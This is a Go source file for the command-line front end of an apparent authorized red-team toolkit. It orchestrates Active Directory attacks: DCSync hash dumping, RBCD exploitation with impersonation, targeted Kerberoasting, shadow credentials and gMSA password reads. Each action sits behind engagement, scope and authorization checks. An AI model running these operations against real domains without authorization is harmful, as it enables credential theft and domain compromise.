// Package adops implements the adioe-adops CLI: authorized AD operations
// (DCSync, RBCD read/write/clear, gMSA password read). Every capability runs
// through the shared operate policy gate and audit envelope.
package adops

import (
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"os"
	"strings"

	"github.com/Ganron007/AD-IOE/internal/adapters/directory"
	"github.com/Ganron007/AD-IOE/internal/adapters/kerberos"
	"github.com/Ganron007/AD-IOE/internal/adapters/rpc"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

// Run executes the adioe-adops CLI.
func Run(args []string, stdout, stderr io.Writer) int {
	rest, ok := cli.PrepareGlobalArgs(args, stderr)
	if !ok {
		return cli.ExitUsage
	}
	args = rest
	if len(args) == 0 {
		usage(stderr)
		return cli.ExitUsage
	}
	switch args[0] {
	case "dcsync":
		return runDCSync(args[1:], stdout, stderr)
	case "rbcd":
		return runRBCD(args[1:], stdout, stderr)
	case "gmsa":
		return runGMSA(args[1:], stdout, stderr)
	case "targeted-kerberoast":
		return runTargetedKerberoast(args[1:], stdout, stderr)
	case "shadowcred":
		if len(args) > 1 && (strings.EqualFold(args[1], "add") || strings.EqualFold(args[1], "auth")) {
			return runShadowCredAuth(args[1:], stdout, stderr)
		}
		return runShadowCred(args[1:], stdout, stderr)
	case "acl":
		return runACLOps(args[1:], stdout, stderr)
	case "backupkey":
		return runBackupKey(args[1:], stdout, stderr)
	case "account":
		return runAccountOps(args[1:], stdout, stderr)
	case "export-secrets":
		return runExportSecrets(args[1:], stdout, stderr)
	case "version", "--version", "-v":
		fmt.Fprintf(stdout, "adioe-adops %s\n", cli.Version)
		return cli.ExitOK
	case "help", "-h", "--help":
		usage(stdout)
		return cli.ExitOK
	default:
		fmt.Fprintf(stderr, "unknown command %q\n\n", args[0])
		usage(stderr)
		return cli.ExitUsage
	}
}

func usage(w io.Writer) {
	fmt.Fprint(w, `adioe-adops — authorized Active Directory operations (operate; engagement workspace required)

Usage:
  adioe-adops dcsync [flags] (--all --nc <NC DN> | --dn <DN> | --account DOMAIN\user | --upn <UPN>)
  adioe-adops rbcd read|write|clear|exploit [flags] --target <DN> [--sid <SID>]...
  adioe-adops gmsa [flags] --target <gMSA DN>
  adioe-adops targeted-kerberoast [flags] --target <DN> --spn <SPN>
  adioe-adops shadowcred add|auth|list|remove [flags] --target <DN>
  adioe-adops acl grant|remove|exploit [flags] --target <DN> --sid <SID> [--right <right>]...
  adioe-adops backupkey [flags] [--out <file>]
  adioe-adops account local-admins|alias-members [flags] [--host <host>] [--rid <n>]
  adioe-adops export-secrets [flags] --input <secretsdump-file> [--out <file>]
  adioe-adops version

Common flags:
  -w, --workspace <dir>   Engagement workspace (kind=engagement, profile=operate; required)
  --authorized            Required explicit authorization flag for operate capabilities
  --dry-run               Run the policy gate + audit record only; perform no network I/O
  --dc <host>             Domain controller host (required; must be in scope)
  -u, --user <name>       Username
  -p, --password <pw>     Password
  -d, --domain <domain>   Domain
  -H, --hashes <LM:NT>    NTLM hashes
  --port <n>              LDAP port for rbcd/gmsa (default 389, or 636 with --ldaps)
  --json                  JSON output where supported

Exit codes: 0 ok, 1 error, 2 usage, 3 policy denied, 4 verification failed.
`)
}

func newFlagSet(name, usageLine string, stderr io.Writer) *flag.FlagSet {
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { fmt.Fprintln(stderr, usageLine) }
	return fs
}

type common struct {
	auth       cli.AuthFlags
	wsDir      string
	authorized bool
	dryRun     bool
	confirmed  bool
	port       int
	asJSON     bool
	preferRC4  bool
}

func registerCommon(fs *flag.FlagSet, c *common) {
	c.auth.Register(fs)
	fs.StringVar(&c.wsDir, "workspace", "", "engagement workspace directory")
	fs.StringVar(&c.wsDir, "w", "", "engagement workspace directory (alias)")
	fs.BoolVar(&c.authorized, "authorized", false, "explicit authorization for operate capability")
	fs.BoolVar(&c.dryRun, "dry-run", false, "policy gate + audit only, no network I/O")
	fs.BoolVar(&c.confirmed, "confirm", false, "confirm destructive action")
	fs.IntVar(&c.port, "port", 0, "LDAP port for rbcd/gmsa")
	fs.BoolVar(&c.asJSON, "json", false, "JSON output")
	fs.BoolVar(&c.preferRC4, "prefer-rc4", false, "prefer RC4 service tickets (default false)")
}

func capability(id, summary, risk string, mutation model.Mutation) policy.Capability {
	return policy.Capability{
		ID: id, Tool: "adioe-adops", Pillar: policy.PillarOperate, Summary: summary,
		Mutation: mutation, TargetKinds: []string{"ldap", "drsuapi"},
		RequiresEngagement: true, RequiresScope: true, Risk: risk,
	}
}

func (c *common) connectLDAP() (*directory.Client, error) {
	return c.connectLDAPDial("")
}

func authRealmKDCs(a cli.AuthFlags) map[string]string {
	if len(a.RealmKDCs) == 0 {
		return nil
	}
	out := make(map[string]string, len(a.RealmKDCs))
	for realm, kdc := range a.RealmKDCs {
		out[strings.ToUpper(strings.TrimSpace(realm))] = strings.TrimSpace(kdc)
	}
	return out
}

func logicalKDCHost(a cli.AuthFlags, fallback string) string {
	if host := strings.TrimSpace(a.DC); host != "" {
		return host
	}
	return strings.TrimSpace(fallback)
}

func kerberosPolicyEndpoints(a cli.AuthFlags, targetHost string) []policy.Endpoint {
	if !a.Kerberos {
		return nil
	}
	return policy.KerberosKDCEndpoints(logicalKDCHost(a, targetHost), authRealmKDCs(a))
}

func pinAuthKerberos(a cli.AuthFlags, approved []policy.Endpoint, targetHost string) (cli.AuthFlags, error) {
	if !a.Kerberos {
		return a, nil
	}
	binding, err := policy.PinKerberosKDC(approved, logicalKDCHost(a, targetHost), authRealmKDCs(a))
	if err != nil {
		return a, err
	}
	a.DC = binding.Home
	if binding.Realms != nil {
		a.RealmKDCs = cli.RealmKDCList(binding.Realms)
	} else {
		a.RealmKDCs = nil
	}
	return a, nil
}

// saveVaultSecrets is a test seam for the shadowcred auth vault batch;
// production uses cli.SaveVaultSecrets, which prompts once per invocation.
var saveVaultSecrets = cli.SaveVaultSecrets

func shadowCredAuthSecretEntries(ntHash, ccachePath string) (map[string][]byte, error) {
	entries := map[string][]byte{"adops/shadowcred.nt_hash": []byte(ntHash + "\n")}
	if strings.TrimSpace(ccachePath) != "" {
		raw, err := os.ReadFile(ccachePath)
		if err != nil {
			return nil, fmt.Errorf("vault: read %s: %w", ccachePath, err)
		}
		entries["adops/shadowcred.ccache"] = raw
	}
	return entries, nil
}

func saveShadowCredAuthSecrets(w *corews.Workspace, ntHash, ccachePath string, stderr io.Writer) ([]string, error) {
	if !cli.ActiveGlobal().SaveSecrets {
		return nil, nil
	}
	if w == nil {
		return nil, fmt.Errorf("vault: workspace is required")
	}
	entries, err := shadowCredAuthSecretEntries(ntHash, ccachePath)
	if err != nil {
		return nil, err
	}
	path, err := saveVaultSecrets(w, entries, stderr)
	if err != nil {
		return nil, fmt.Errorf("vault: %w", err)
	}
	return []string{path}, nil
}

func (c *common) ldapConnectOptions(dialHost string, approved []policy.Endpoint) (directory.ConnectOptions, error) {
	opts := directory.ConnectOptions{
		Host: strings.TrimSpace(c.auth.DC), DialHost: dialHost, Port: c.port, Domain: c.auth.Domain, User: c.auth.User,
		Password: c.auth.Password, Hashes: c.auth.Hashes, UseLDAPS: c.auth.LDAPS,
		UseKerberos: c.auth.Kerberos, StartTLS: c.auth.StartTLS, InsecureSkipVerify: c.auth.Insecure,
		KDC: c.auth.DC, Realm: strings.ToUpper(strings.TrimSpace(c.auth.Domain)),
		CCache: c.auth.CCache, Kirbi: c.auth.Kirbi, Keytab: c.auth.Keytab, AESKey: c.auth.AESKey,
		RealmKDCs: authRealmKDCs(c.auth),
	}
	if c.auth.Kerberos {
		binding, err := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, opts.Host), authRealmKDCs(c.auth))
		if err != nil {
			return directory.ConnectOptions{}, err
		}
		opts.KDC = binding.Home
		opts.RealmKDCs = binding.Realms
	}
	return opts, nil
}

func (c *common) connectLDAPDial(dialHost string) (*directory.Client, error) {
	opts, err := c.ldapConnectOptions(dialHost, nil)
	if err != nil {
		return nil, err
	}
	return directory.Connect(opts)
}

func hostOpsFromAuth(a cli.AuthFlags, host string) rpc.HostOpsOptions {
	return rpc.HostOpsOptions{
		Host: host, Domain: a.Domain, User: a.User, Password: a.Password, Hashes: a.Hashes,
		Kerberos: a.Kerberos, KDC: a.DC, Realm: strings.ToUpper(strings.TrimSpace(a.Domain)),
		CCache: a.CCache, Kirbi: a.Kirbi, Keytab: a.Keytab, AESKey: a.AESKey, SPN: a.SPN,
		ServerName: host, RealmKDCs: authRealmKDCs(a),
	}
}

func kerberosOptionsFromAuth(a cli.AuthFlags, realm, kdc string) kerberos.ClientOptions {
	realm = strings.ToUpper(strings.TrimSpace(realm))
	return kerberos.ClientOptions{
		Username: a.User, Realm: realm, KDC: strings.TrimSpace(kdc),
		Password: a.Password, NTHashHex: ntHashOnly(a.Hashes), AESKeyHex: a.AESKey,
		KeytabPath: a.Keytab, CCachePath: a.CCache, KirbiPath: a.Kirbi,
		PKINITCertPath: a.PKINITCert, PKINITKeyPath: a.PKINITKey,
		PKINITKDCCertPath: a.PKINITKDCCert, PKINITAnchorPaths: []string(a.PKINITCAs),
		PKINITInsecure: a.PKINITInsecure, RealmKDCs: authRealmKDCs(a),
		KDCResolver: kerberos.PinnedKDCResolver(realm, kdc, authRealmKDCs(a)),
	}
}

func (c *common) ldapDialHostFromApproved(approved []policy.Endpoint) (string, error) {
	targetEP := c.ldapEndpoint()
	pinned, ok := policy.FirstApprovedEndpoint(approved, targetEP.Host, targetEP.Port)
	if !ok {
		return "", fmt.Errorf("policy allowed LDAP target %s:%d but returned no matching pinned endpoint", targetEP.Host, targetEP.Port)
	}
	if (!c.auth.LDAPS && !c.auth.StartTLS) || c.auth.Insecure {
		if host := pinned.DialHost(); host != strings.TrimSpace(c.auth.DC) {
			return host, nil
		}
	}
	return "", nil
}

func (c *common) connectLDAPPinned(approved []policy.Endpoint) (*directory.Client, error) {
	dialHost, err := c.ldapDialHostFromApproved(approved)
	if err != nil {
		return nil, err
	}
	opts, err := c.ldapConnectOptions(dialHost, approved)
	if err != nil {
		return nil, err
	}
	return directory.Connect(opts)
}

func endpointFor(host string, port int, defaultPort int) policy.Endpoint {
	if port == 0 {
		port = defaultPort
	}
	return policy.Endpoint{Host: strings.TrimSpace(host), Port: port}
}

func (c *common) ldapEndpoint() policy.Endpoint {
	port := c.port
	if port == 0 {
		if c.auth.LDAPS {
			port = 636
		} else {
			port = 389
		}
	}
	return policy.Endpoint{Host: strings.TrimSpace(c.auth.DC), Port: port}
}

func runDCSync(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("dcsync", "usage: adioe-adops dcsync [flags] (--all --nc <DN> | --dn <DN> | --account DOMAIN\\user | --upn <UPN>)", stderr)
	var c common
	registerCommon(fs, &c)
	all := fs.Bool("all", false, "replicate the whole naming context")
	nc := fs.String("nc", "", "naming context DN for --all")
	dn := fs.String("dn", "", "target account DN")
	account := fs.String("account", "", "target account DOMAIN\\user")
	upn := fs.String("upn", "", "target account UPN")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc <host> is required")
		return cli.ExitUsage
	}
	selectors := 0
	if *all {
		selectors++
	}
	if *dn != "" {
		selectors++
	}
	if *account != "" {
		selectors++
	}
	if *upn != "" {
		selectors++
	}
	if selectors != 1 || (*all && strings.TrimSpace(*nc) == "") {
		fmt.Fprintln(stderr, "error: exactly one of --all --nc <DN>, --dn, --account or --upn is required")
		return cli.ExitUsage
	}
	kdc := strings.TrimSpace(c.auth.DC)
	opts := rpc.DCSyncOptions{
		Host: kdc, Domain: c.auth.Domain, User: c.auth.User, Password: c.auth.Password, Hashes: c.auth.Hashes,
		Kerberos: c.auth.Kerberos, KDC: kdc, Realm: strings.ToUpper(strings.TrimSpace(c.auth.Domain)),
		CCache: c.auth.CCache, Kirbi: c.auth.Kirbi, Keytab: c.auth.Keytab, AESKey: c.auth.AESKey,
		SPN: c.auth.SPN, RealmKDCs: authRealmKDCs(c.auth),
	}
	asJSON := c.asJSON
	printAccounts := func(accounts []rpc.DCSyncAccountSecrets) {
		if asJSON {
			_ = cli.WriteJSON(stdout, accounts)
			return
		}
		for _, a := range accounts {
			fmt.Fprintln(stdout, a.SecretsdumpLine())
		}
	}
	endpoints := []policy.Endpoint{endpointFor(kdc, 0, 135)}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.dcsync", "Replicate AD secrets via DRSUAPI (DCSync)", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		pinned, ok := policy.FirstApprovedEndpoint(approved, kdc, 135)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned endpoint")
		}
		opts.Host = pinned.DialHost()
		if c.auth.Kerberos {
			binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))
			if berr != nil {
				return "", nil, berr
			}
			opts.KDC = binding.Home
			opts.RealmKDCs = binding.Realms
		}
		if strings.TrimSpace(opts.SPN) == "" {
			opts.SPN = "host/" + kdc
		}
		opts.AuthorizePort = func(_ string, port int) error {
			_, err := (&policy.Gate{}).AuthorizePort(w, pinned, port)
			return err
		}
		saveAccounts := func(accounts []rpc.DCSyncAccountSecrets) ([]string, error) {
			if !cli.ActiveGlobal().SaveSecrets {
				return nil, nil
			}
			var b strings.Builder
			for _, a := range accounts {
				b.WriteString(a.SecretsdumpLine())
				b.WriteByte('\n')
			}
			path, err := cli.SaveVaultSecrets(w, map[string][]byte{"adops/dcsync": []byte(b.String())}, stderr)
			if err != nil {
				return nil, fmt.Errorf("vault: %w", err)
			}
			return []string{path}, nil
		}
		if *all {
			accounts, err := rpc.DCSyncAll(opts, *nc)
			if err != nil {
				return "", nil, err
			}
			printAccounts(accounts)
			artifacts, err := saveAccounts(accounts)
			if err != nil {
				return "", nil, err
			}
			return fmt.Sprintf("DCSync completed for %d account(s)", len(accounts)), artifacts, nil
		}
		var (
			sec rpc.DCSyncAccountSecrets
			err error
		)
		switch {
		case *dn != "":
			sec, err = rpc.DCSyncByDN(opts, *dn)
		case *account != "":
			sec, err = rpc.DCSyncByAccount(opts, *account)
		default:
			sec, err = rpc.DCSyncByUPN(opts, *upn)
		}
		if err != nil {
			return "", nil, err
		}
		printAccounts([]rpc.DCSyncAccountSecrets{sec})
		artifacts, err := saveAccounts([]rpc.DCSyncAccountSecrets{sec})
		if err != nil {
			return "", nil, err
		}
		return fmt.Sprintf("DCSync completed for %s", sec.SAMAccountName), artifacts, nil
	})
}

func runRBCD(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "usage: adioe-adops rbcd read|write|clear [flags] --target <DN> [--sid <SID>]...")
		return cli.ExitUsage
	}
	action := strings.ToLower(args[0])
	switch action {
	case "read", "write", "clear", "exploit":
	default:
		fmt.Fprintf(stderr, "error: unknown rbcd action %q (valid: read, write, clear, exploit)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("rbcd "+action, "usage: adioe-adops rbcd read|write|clear|exploit [flags] --target <DN> [--sid <SID>]...", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "target object DN")
	var sids cli.StringList
	fs.Var(&sids, "sid", "allowed SID (repeatable; write/exploit)")
	impersonate := fs.String("impersonate", "", "user to impersonate (exploit)")
	out := fs.String("out", "", "write service ticket to kirbi file (exploit)")
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc <host> is required")
		return cli.ExitUsage
	}
	if strings.TrimSpace(*target) == "" {
		fmt.Fprintln(stderr, "error: --target <DN> is required")
		return cli.ExitUsage
	}
	if action == "write" && len(sids) == 0 {
		fmt.Fprintln(stderr, "error: at least one --sid is required for rbcd write")
		return cli.ExitUsage
	}
	if action == "exploit" && (len(sids) == 0 || strings.TrimSpace(c.auth.SPN) == "" || strings.TrimSpace(*impersonate) == "") {
		fmt.Fprintln(stderr, "error: rbcd exploit requires --sid, --spn and --impersonate")
		return cli.ExitUsage
	}
	mutation := model.MutationRead
	risk := "medium"
	if action != "read" {
		mutation = model.MutationWrite
		risk = "high"
	}
	if action == "clear" {
		mutation = model.MutationDestructive
	}
	kdc := strings.TrimSpace(c.auth.DC)
	dn := *target
	allowed := []string(sids)
	asJSON := c.asJSON
	endpoints := []policy.Endpoint{c.ldapEndpoint()}
	if action == "exploit" || c.auth.Kerberos {
		endpoints = append(endpoints, policy.KerberosKDCEndpoints(logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))...)
	}
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.rbcd."+action, "RBCD "+action+" operation", risk, mutation),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, Confirmed: c.confirmed, DryRun: c.dryRun,
		Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		switch action {
		case "read":
			out, err := client.ReadRBCD(dn)
			if err != nil {
				return "", nil, err
			}
			if asJSON {
				_ = cli.WriteJSON(stdout, out)
			} else if len(out) == 0 {
				fmt.Fprintln(stdout, "no RBCD entries")
			} else {
				for _, sid := range out {
					fmt.Fprintln(stdout, sid)
				}
			}
			return fmt.Sprintf("RBCD read completed for %s", dn), nil, nil
		case "write":
			if err := client.WriteRBCD(dn, allowed...); err != nil {
				return "", nil, err
			}
			return fmt.Sprintf("RBCD updated for %s (%d allowed SID(s))", dn, len(allowed)), nil, nil
		case "exploit":
			binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))
			if berr != nil {
				return "", nil, berr
			}
			exploitCommon := c
			exploitCommon.auth.DC = binding.Home
			if binding.Realms != nil {
				exploitCommon.auth.RealmKDCs = cli.RealmKDCList(binding.Realms)
			} else {
				exploitCommon.auth.RealmKDCs = nil
			}
			return runRBCDExploit(client, exploitCommon, dn, allowed, c.auth.SPN, *impersonate, *out, stdout)
		default:
			if err := client.ClearRBCD(dn); err != nil {
				return "", nil, err
			}
			return fmt.Sprintf("RBCD cleared for %s", dn), nil, nil
		}
	})
}

func ntHashOnly(hashes string) string {
	h := strings.TrimSpace(hashes)
	if i := strings.LastIndex(h, ":"); i >= 0 {
		return strings.TrimSpace(h[i+1:])
	}
	return h
}

func runTargetedKerberoast(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("targeted-kerberoast", "usage: adioe-adops targeted-kerberoast [flags] --target <DN> --spn <SPN>", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "target object DN")
	format := fs.String("format", "hashcat", "hash format: hashcat or john")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(*target) == "" || strings.TrimSpace(c.auth.SPN) == "" {
		fmt.Fprintln(stderr, "error: --dc, --target and --spn are required")
		return cli.ExitUsage
	}
	kdc := strings.TrimSpace(c.auth.DC)
	dn, spn, fmtName := *target, c.auth.SPN, *format
	realm := strings.ToUpper(strings.TrimSpace(c.auth.Domain))
	kopts := kerberosOptionsFromAuth(c.auth, realm, kdc)
	kopts.PreferRC4 = c.preferRC4
	endpoints := []policy.Endpoint{c.ldapEndpoint()}
	endpoints = append(endpoints, policy.KerberosKDCEndpoints(logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.targeted-kerberoast", "Temporarily set an SPN and Kerberoast the target", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{kdc},
		Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		binding, berr := policy.PinKerberosKDC(approved, logicalKDCHost(c.auth, kdc), authRealmKDCs(c.auth))
		if berr != nil {
			return "", nil, berr
		}
		kopts.KDC = binding.Home
		kopts.RealmKDCs = binding.Realms
		kopts.KDCResolver = kerberos.PinnedKDCResolver(kopts.Realm, kopts.KDC, kopts.RealmKDCs)
		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		var hash string
		if err := client.TargetedKerberoast(dn, spn, func() error {
			var kerbErr error
			hash, kerbErr = kerberos.Kerberoast(kopts, spn, fmtName)
			return kerbErr
		}); err != nil {
			return "", nil, err
		}
		fmt.Fprintln(stdout, hash)
		return fmt.Sprintf("targeted Kerberoast completed for %s (hash printed to stdout)", dn), nil, nil
	})
}

func runShadowCred(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "usage: adioe-adops shadowcred list|remove [flags] --target <DN>")
		return cli.ExitUsage
	}
	action := strings.ToLower(args[0])
	if action != "list" && action != "remove" {
		fmt.Fprintf(stderr, "error: unknown shadowcred action %q (valid: list, remove)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("shadowcred "+action, "usage: adioe-adops shadowcred list|remove [flags] --target <DN> [--identifier <id>]", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "target object DN")
	identifier := fs.String("identifier", "", "remove only this KeyCredentialLink identifier")
	all := fs.Bool("all", false, "remove every KeyCredentialLink (requires --confirm)")
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.DC) == "" || strings.TrimSpace(*target) == "" {
		fmt.Fprintln(stderr, "error: --dc and --target are required")
		return cli.ExitUsage
	}
	if action == "remove" && strings.TrimSpace(*identifier) == "" && !*all {
		fmt.Fprintln(stderr, "error: shadowcred remove requires --identifier <id> or explicit --all")
		return cli.ExitUsage
	}
	kdc, dn := strings.TrimSpace(c.auth.DC), *target
	if action == "list" {
		endpoints := []policy.Endpoint{c.ldapEndpoint()}
		endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
		return oprun.ExecutePinned(oprun.Spec{
			Capability:   capability("operate.adops.shadowcred.list", "List KeyCredentialLink entries", "medium", model.MutationRead),
			WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{kdc},
			Endpoints: endpoints, Args: args,
		}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
			client, err := c.connectLDAPPinned(approved)
			if err != nil {
				return "", nil, err
			}
			defer client.Close()
			vals, err := client.GetKeyCredentialLinks(dn)
			if err != nil {
				return "", nil, err
			}
			if c.asJSON {
				_ = cli.WriteJSON(stdout, vals)
			} else {
				for _, v := range vals {
					fmt.Fprintln(stdout, v)
				}
			}
			return fmt.Sprintf("%d KeyCredentialLink entr(ies) for %s", len(vals), dn), nil, nil
		})
	}
	endpoints := []policy.Endpoint{c.ldapEndpoint()}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.shadowcred.remove", "Remove KeyCredentialLink entries", "high", model.MutationDestructive),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Confirmed: c.confirmed, Targets: []string{kdc},
		Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		keep := keepKeyCredentialExcept(*identifier)
		if *all {
			keep = func([]byte) bool { return false }
		}
		if err := client.RemoveKeyCredentialLinks(dn, keep); err != nil {
			return "", nil, err
		}
		return fmt.Sprintf("KeyCredentialLink entries removed for %s", dn), nil, nil
	})
}

func runGMSA(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("gmsa", "usage: adioe-adops gmsa [flags] --target <gMSA DN>", stderr)
	var c common
	registerCommon(fs, &c)
	target := fs.String("target", "", "gMSA object DN")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc <host> is required")
		return cli.ExitUsage
	}
	if strings.TrimSpace(*target) == "" {
		fmt.Fprintln(stderr, "error: --target <gMSA DN> is required")
		return cli.ExitUsage
	}
	kdc := strings.TrimSpace(c.auth.DC)
	dn := *target
	asJSON := c.asJSON
	endpoints := []policy.Endpoint{c.ldapEndpoint()}
	endpoints = append(endpoints, kerberosPolicyEndpoints(c.auth, kdc)...)
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("operate.adops.gmsa", "Read a gMSA managed password", "high", model.MutationWrite),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun,
		Targets: []string{kdc}, Endpoints: endpoints, Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		client, err := c.connectLDAPPinned(approved)
		if err != nil {
			return "", nil, err
		}
		defer client.Close()
		info, err := client.ReadGMSAPasswordInfo(dn)
		if err != nil {
			return "", nil, err
		}
		var artifacts []string
		if cli.ActiveGlobal().SaveSecrets {
			raw, merr := json.Marshal(map[string]any{
				"dn":                                dn,
				"password":                          info.Password,
				"nt_hash":                           info.NTHashHex,
				"has_previous_password":             info.HasPreviousPassword,
				"query_password_interval_ticks":     info.QueryPasswordIntervalTicks,
				"unchanged_password_interval_ticks": info.UnchangedPasswordIntervalTicks,
			})
			if merr != nil {
				return "", nil, merr
			}
			path, verr := cli.SaveVaultSecrets(w, map[string][]byte{"adops/gmsa": raw}, stderr)
			if verr != nil {
				return "", nil, fmt.Errorf("vault: %w", verr)
			}
			artifacts = []string{path}
		}
		if asJSON {
			_ = cli.WriteJSON(stdout, struct {
				DN                             string `json:"dn"`
				Password                       string `json:"password"`
				NTHash                         string `json:"nt_hash"`
				HasPreviousPassword            bool   `json:"has_previous_password"`
				QueryPasswordIntervalTicks     int64  `json:"query_password_interval_ticks"`
				UnchangedPasswordIntervalTicks int64  `json:"unchanged_password_interval_ticks"`
			}{
				DN: dn, Password: info.Password, NTHash: info.NTHashHex,
				HasPreviousPassword:            info.HasPreviousPassword,
				QueryPasswordIntervalTicks:     info.QueryPasswordIntervalTicks,
				UnchangedPasswordIntervalTicks: info.UnchangedPasswordIntervalTicks,
			})
		} else {
			fmt.Fprintf(stdout, "password: %s\nnt_hash: %s\nhas_previous_password: %t\nquery_password_interval_ticks: %d\nunchanged_password_interval_ticks: %d\n",
				info.Password, info.NTHashHex, info.HasPreviousPassword, info.QueryPasswordIntervalTicks, info.UnchangedPasswordIntervalTicks)
		}
		return fmt.Sprintf("gMSA password read for %s", dn), artifacts, nil
	})
}
